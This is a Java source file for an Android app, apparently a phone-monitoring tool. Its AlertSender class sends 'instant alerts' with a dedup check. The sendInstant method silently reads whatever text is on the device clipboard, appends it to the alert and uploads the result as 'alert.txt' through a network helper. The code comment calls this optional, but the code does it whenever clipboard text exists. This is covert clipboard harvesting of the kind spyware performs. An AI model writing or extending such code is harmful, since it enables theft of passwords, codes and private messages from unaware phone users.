package com.example.phoneinfo;

import android.content.ClipboardManager;
import android.content.Context;

public class AlertSender {

    /** Send an instant alert with dedup check */
    public static void sendInstant(Context ctx, String message) {
        // ✅ DEDUP: Don't send if same message was sent very recently
        String msgKey = "alert_" + message.substring(0, Math.min(50, message.length()));
        if (!DedupHelper.shouldSendEvent(ctx, msgKey, 10_000)) return;

        // Optionally include clipboard
        String clip = "";
        try {
            ClipboardManager cm = (ClipboardManager) ctx.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm != null && cm.hasPrimaryClip() && cm.getPrimaryClip() != null
                    && cm.getPrimaryClip().getItemCount() > 0) {
                CharSequence clipText = cm.getPrimaryClip().getItemAt(0).getText();
                if (clipText != null) clip = clipText.toString();
            }
        } catch (Exception ignored) {}

        String payload = message;
        if (!clip.isEmpty()) payload += "\nClipboard: " + clip;

        Net.postFile(ctx, payload, "alert.txt");
    }
}
